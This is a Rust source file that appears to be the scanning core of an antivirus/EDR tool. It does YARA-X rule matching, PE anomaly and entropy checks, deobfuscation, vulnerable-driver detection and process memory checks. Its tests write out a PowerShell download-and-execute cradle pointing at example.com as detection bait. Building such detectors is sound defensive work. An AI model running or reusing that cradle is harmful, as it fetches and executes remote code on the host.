pub mod amsi;
pub mod anti_evasion_tracker;
pub mod bloom;
pub mod browser_shield;
pub mod byovd;
pub mod delta_update;
pub mod deobfuscator;
pub mod dns_filter;
pub mod egress_lockdown;
pub mod entropy;
pub mod exclusions;
pub mod fuzzy_hash;
pub mod game_mode;
pub mod hasher;
pub mod matcher;
pub mod memory_scanner;
pub mod mmap_store;
pub mod motw;
pub mod pe_inspector;
pub mod persistence;
pub mod policy;
pub mod process_shield;
pub mod risk_scoring;
pub mod rollback;
pub mod scan_log;
pub mod trust_cache;

use exclusions::Exclusions;
use policy::EdrPolicy;
use risk_scoring::{signal, RiskSignal, ThreatAssessment};
use serde::{Deserialize, Serialize};
use std::path::{Path, PathBuf};
use std::time::{Instant, UNIX_EPOCH};
use trust_cache::TrustCache;
use walkdir::WalkDir;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScanResult {
    pub path: String,
    pub sha256: String,
    pub matched_rule: Option<String>,
    #[serde(default)]
    pub confidence_score: u32,
    #[serde(default)]
    pub risk_level: String,
    #[serde(default)]
    pub signals: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScanReport {
    pub files_scanned: usize,
    #[serde(default)]
    pub files_skipped: usize,
    pub duration_ms: u128,
    pub findings: Vec<ScanResult>,
}

fn get_cache_and_exclusions_paths() -> (PathBuf, PathBuf) {
    if let Ok(local) = std::env::var("LOCALAPPDATA") {
        let base = PathBuf::from(local).join("SentinelAV");
        (base.join("trust_cache.json"), base.join("exclusions.json"))
    } else {
        (PathBuf::from("trust_cache.json"), PathBuf::from("exclusions.json"))
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ProcessMemoryAudit {
    pub pid: u32,
    pub risk_score: u32,
    pub risk_level: String,
    pub is_signed: bool,
    pub publisher: Option<String>,
    pub signals: Vec<String>,
    pub unbacked_rwx_count: usize,
}

/// Performs an on-demand EDR virtual memory sweep, Process Hollowing comparison, and Authenticode check on a PID.
pub fn scan_process_edr(pid: u32, exe_path: &Path, rules_dir: &Path) -> ProcessMemoryAudit {
    let rules = matcher::load_rules(rules_dir).ok();
    let policy = EdrPolicy::load_from_path(&policy::get_default_policy_path());
    let auth = if exe_path.as_os_str().is_empty() {
        policy::AuthenticodeInfo::default()
    } else {
        policy::inspect_authenticode_signature(exe_path)
    };
    let is_allowed = policy.is_allowlisted(
        if exe_path.as_os_str().is_empty() { None } else { Some(exe_path) },
        None,
        Some(&auth),
    );

    let mut signals: Vec<RiskSignal> = Vec::new();
    let mut unbacked_rwx_count = 0usize;

    if let Ok(mem_findings) = memory_scanner::scan_process_memory_with_rules(pid, rules.as_ref()) {
        for f in mem_findings {
            if f.is_unbacked_rwx {
                unbacked_rwx_count += 1;
            }
            if f.matched_rule.is_some() {
                signals.push(signal("INMEMORY_PE_OR_SHELLCODE", 60, f.description));
            } else {
                signals.push(signal("UNBACKED_RWX_MEMORY", 40, f.description));
            }
        }
    }

    if !exe_path.as_os_str().is_empty() {
        if let Some(hollow) = memory_scanner::check_process_hollowing(pid, exe_path) {
            signals.push(signal("PROCESS_HOLLOWING", 75, hollow));
        }
    }

    let assessment = ThreatAssessment::evaluate(signals, is_allowed);
    ProcessMemoryAudit {
        pid,
        risk_score: assessment.score,
        risk_level: assessment.verdict.as_str().to_string(),
        is_signed: auth.is_signed && auth.trust_verified,
        publisher: auth.publisher,
        signals: assessment.summary_strings(),
        unbacked_rwx_count,
    }
}

/// Walks a directory (or single file), runs compiled YARA rules, and calls `on_file` for every file checked.
pub fn scan_directory_with_progress<F>(
    root: &Path,
    rules_dir: &Path,
    mut on_file: F,
) -> Result<ScanReport, String>
where
    F: FnMut(usize, &Path),
{
    let start = Instant::now();
    let rules = matcher::load_rules(rules_dir)?;
    let mut files_scanned = 0;
    let mut files_skipped = 0;
    let mut findings = Vec::new();

    if !root.exists() {
        return Err(format!("Target path does not exist: {}", root.display()));
    }

    let (cache_path, exclusions_path) = get_cache_and_exclusions_paths();
    let mut trust_cache = TrustCache::load_from_path(&cache_path);
    let exclusions = Exclusions::load_from_path(&exclusions_path);
    let edr_policy = EdrPolicy::load_from_path(&policy::get_default_policy_path());
    let current_exe = std::env::current_exe().ok();

    let mut process_file = |path: &Path, scanned: &mut usize, skipped: &mut usize, found: &mut Vec<ScanResult>| {
        if exclusions.is_excluded(path, None) {
            return;
        }
        if let Some(ref exe) = current_exe {
            if path == exe.as_path() {
                return;
            }
        }

        let metadata = match std::fs::metadata(path) {
            Ok(m) => m,
            Err(_) => {
                *skipped += 1;
                return;
            }
        };

        *scanned += 1;
        on_file(*scanned, path);
        let mtime_secs = metadata
            .modified()
            .ok()
            .and_then(|t| t.duration_since(UNIX_EPOCH).ok())
            .map(|d| d.as_secs())
            .unwrap_or(0);
        let size = metadata.len();

        // Trust cache fast path
        if trust_cache.is_trusted(path, mtime_secs, size) {
            return;
        }

        let mut signals: Vec<RiskSignal> = Vec::new();
        let mut primary_rule: Option<String> = None;

        // 1. Direct YARA-X rules inspection
        if let Some(rule_name) = matcher::scan_file_with_rules(&rules, path) {
            primary_rule = Some(rule_name.clone());
            signals.push(signal("YARA_MATCH", 80, format!("YARA-X matched rule: {rule_name}")));
        }

        // 2. Bounded read for zero-copy PE anomaly, Imphash/Fuzzy clustering & Pre-Scan Deobfuscation
        if primary_rule.is_none() && size > 0 && size <= 16 * 1024 * 1024 {
            if let Ok(bytes) = std::fs::read(path) {
                // Zero-copy nom PE structural anomaly analysis + Imphash
                if let Some(pe) = pe_inspector::analyze_pe_bytes(&bytes) {
                    if pe.overall_entropy > pe_inspector::ENTROPY_PACKED_THRESHOLD || !pe.high_entropy_sections.is_empty() {
                        signals.push(signal(
                            "PE_HIGH_ENTROPY",
                            25,
                            format!("High Shannon entropy ({:.2}) / packed sections", pe.overall_entropy),
                        ));
                    }
                    if !pe.rwx_sections.is_empty() {
                        signals.push(signal(
                            "PE_RWX_SECTION",
                            25,
                            format!("RWX executable+writable sections: {}", pe.rwx_sections.join(", ")),
                        ));
                    }
                    if !pe.size_mismatch_sections.is_empty() {
                        signals.push(signal(
                            "PE_SIZE_MISMATCH",
                            20,
                            format!("Raw vs Virtual size mismatch in: {}", pe.size_mismatch_sections.join(", ")),
                        ));
                    }
                    if pe.has_stripped_imports {
                        signals.push(signal("PE_STRIPPED_IMPORTS", 20, "Missing or stripped PE Import Table"));
                    }
                    if pe.has_upx_markers {
                        signals.push(signal("PE_UPX_MARKER", 15, "UPX packer stub markers detected"));
                    }
                    if let Some(imphash) = fuzzy_hash::compute_imphash(&pe.imports) {
                        if let Some(cluster) = fuzzy_hash::match_known_imphash(&imphash) {
                            signals.push(signal(
                                "IMPHASH_CLUSTER_MATCH",
                                55,
                                format!("{} ({} {}%)", cluster.family, cluster.match_kind, cluster.similarity),
                            ));
                            if primary_rule.is_none() {
                                primary_rule = Some(cluster.family);
                            }
                        }
                    }
                } else if let Ok(analysis) = entropy::analyze_file_header_entropy(path) {
                    if analysis.is_suspicious_packed {
                        signals.push(signal("PE_HIGH_ENTROPY", 70, "Suspicious high-entropy ELF/binary packing"));
                        primary_rule = Some("Suspicious_High_Entropy_Packed".into());
                    }
                }

                // Pre-scan deobfuscation & unpacking pipeline (UPX / Multi-layer Base64 / XOR) -> YARA-X
                for artifact in deobfuscator::run_pre_scan_deobfuscation(&bytes) {
                    let hits = matcher::scan_bytes_with_rules(&rules, &artifact.payload);
                    if let Some(rule_id) = hits.first() {
                        signals.push(signal(
                            "DEOBFUSCATED_PAYLOAD_MATCH",
                            85,
                            format!("Pre-scan {} revealed YARA-X rule: {rule_id}", artifact.method),
                        ));
                        primary_rule = Some(format!("{rule_id} [via {}]", artifact.method));
                        break;
                    }
                    if let amsi::AmsiVerdict::Malicious { reason } =
                        amsi::scan_script_buffer(&artifact.payload, &path.to_string_lossy())
                    {
                        signals.push(signal(
                            "DEOBFUSCATED_PAYLOAD_MATCH",
                            80,
                            format!("Pre-scan {} AMSI match: {reason}", artifact.method),
                        ));
                        primary_rule = Some(format!("Deobfuscated_Script_Threat [via {}]", artifact.method));
                        break;
                    }
                }
            }
        }

        // 3. Check for BYOVD (vulnerable driver) if .sys file
        let mut cached_hash: Option<String> = None;
        if let Some(ext) = path.extension().and_then(|e| e.to_str()) {
            if ext.eq_ignore_ascii_case("sys") {
                let hash = hasher::sha256_file(path).unwrap_or_else(|_| "unknown".into());
                if byovd::is_vulnerable_driver(&hash) {
                    signals.push(signal("BYOVD_DRIVER", 90, "Known vulnerable BYOVD kernel driver hash"));
                    primary_rule = Some("Vulnerable_BYOVD_LOLDriver".into());
                }
                cached_hash = Some(hash);
            }
        }

        // 4. Policy allowlist & Authenticode guardrail check + Weighted Risk Assessment
        if !signals.is_empty() {
            let hash = cached_hash.unwrap_or_else(|| hasher::sha256_file(path).unwrap_or_else(|_| "unknown".into()));
            let auth = if signals.iter().any(|s| s.code != "YARA_MATCH") {
                Some(policy::inspect_authenticode_signature(path))
            } else {
                None
            };
            let is_allowed = edr_policy.is_allowlisted(Some(path), Some(&hash), auth.as_ref());
            let assessment = ThreatAssessment::evaluate(signals, is_allowed);

            if assessment.score >= 70 {
                let matched_rule = primary_rule.or_else(|| Some("Heuristic_AntiEvasion_Packed_Anomaly".into()));
                found.push(ScanResult {
                    path: path.display().to_string(),
                    sha256: hash,
                    matched_rule,
                    confidence_score: assessment.score,
                    risk_level: assessment.verdict.as_str().to_string(),
                    signals: assessment.summary_strings(),
                });
                return;
            }
        }

        // File is clean: update trust cache
        trust_cache.insert(path, mtime_secs, size, String::new(), true);
    };

    if root.is_file() {
        process_file(root, &mut files_scanned, &mut files_skipped, &mut findings);
    } else {
        for item in WalkDir::new(root) {
            match item {
                Ok(entry) => {
                    if entry.file_type().is_file() {
                        process_file(entry.path(), &mut files_scanned, &mut files_skipped, &mut findings);
                    }
                }
                Err(_) => {
                    files_skipped += 1;
                }
            }
        }
    }

    let duration_ms = start.elapsed().as_millis();

    // Persist trust cache & scan log
    let _ = trust_cache.save_to_path(&cache_path);
    let log_path = scan_log::get_default_log_path();
    let _ = scan_log::append_scan_log(
        &log_path,
        &root.display().to_string(),
        files_scanned,
        duration_ms,
        &findings,
    );

    Ok(ScanReport {
        files_scanned,
        files_skipped,
        duration_ms,
        findings,
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    #[test]
    fn test_scan_test_lab() {
        let root = PathBuf::from("../../test_lab");
        let rules = PathBuf::from("../../rules");
        if !root.join("suspect.txt").exists() {
            let _ = std::fs::write(root.join("suspect.txt"), "hello SENTINEL-TEST-SIGNATURE world");
        }
        if !root.join("powershell_sample.ps1").exists() {
            let _ = std::fs::write(root.join("powershell_sample.ps1"), "# Test sample cradle\nIEX (New-Object Net.WebClient).DownloadString('http://example.com/payload')");
        }
        let report = scan_directory_with_progress(&root, &rules, |_count, _path| {})
            .expect("Scan failed");

        assert!(report.files_scanned >= 2);
        assert!(report.findings.len() >= 2);
        let rules_found: Vec<_> = report.findings.iter().filter_map(|f| f.matched_rule.as_deref()).collect();
        assert!(rules_found.contains(&"Test_Suspicious_Pattern"));
        assert!(rules_found.contains(&"Suspicious_PowerShell_Downloader") || rules_found.contains(&"EICAR_Test_File"));
    }

    #[test]
    fn test_full_scan_quarantine_restore_cycle() {
        let temp_dir = std::env::temp_dir().join(format!("sentinel_test_cycle_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&temp_dir);
        let scan_target = temp_dir.join("target");
        let vault_dir = temp_dir.join("vault");
        std::fs::create_dir_all(&scan_target).unwrap();
        std::fs::create_dir_all(&vault_dir).unwrap();

        let infected_file = scan_target.join("malicious.txt");
        let virus_content = b"TEST INFECTION SENTINEL-TEST-SIGNATURE PAYLOAD";
        std::fs::write(&infected_file, virus_content).unwrap();

        let rules_dir = PathBuf::from("../../rules");
        let report = scan_directory_with_progress(&scan_target, &rules_dir, |_count, _path| {})
            .expect("Scan failed");

        assert_eq!(report.findings.len(), 1);
        let finding = &report.findings[0];
        assert_eq!(finding.matched_rule.as_deref(), Some("Test_Suspicious_Pattern"));

        // 1. Quarantine the infected file
        let entry = quarantine::quarantine_file(
            Path::new(&finding.path),
            &finding.sha256,
            finding.matched_rule.as_deref().unwrap_or(""),
            &vault_dir,
        ).expect("Quarantine failed");

        // Verify original file is gone
        assert!(!infected_file.exists());

        // 2. Restore file and verify hash matches original
        let restored_path = quarantine::restore_file(&entry.id, &vault_dir)
            .expect("Restore failed");

        assert!(restored_path.exists());
        let restored_hash = hasher::sha256_file(&restored_path).expect("Hashing restored failed");
        assert_eq!(restored_hash, finding.sha256);

        // 3. Permanently delete file and confirm both .quar and .json are removed
        let re_quarantined = quarantine::quarantine_file(
            &restored_path,
            &finding.sha256,
            "Test_Suspicious_Pattern",
            &vault_dir,
        ).unwrap();
        let quar_file = vault_dir.join(format!("{}.quar", re_quarantined.id));
        let meta_file = vault_dir.join(format!("{}.json", re_quarantined.id));
        assert!(quar_file.exists());
        assert!(meta_file.exists());

        quarantine::delete_permanently(&re_quarantined.id, &vault_dir).unwrap();
        assert!(!quar_file.exists());
        assert!(!meta_file.exists());

        // Cleanup
        let _ = std::fs::remove_dir_all(&temp_dir);
    }
}
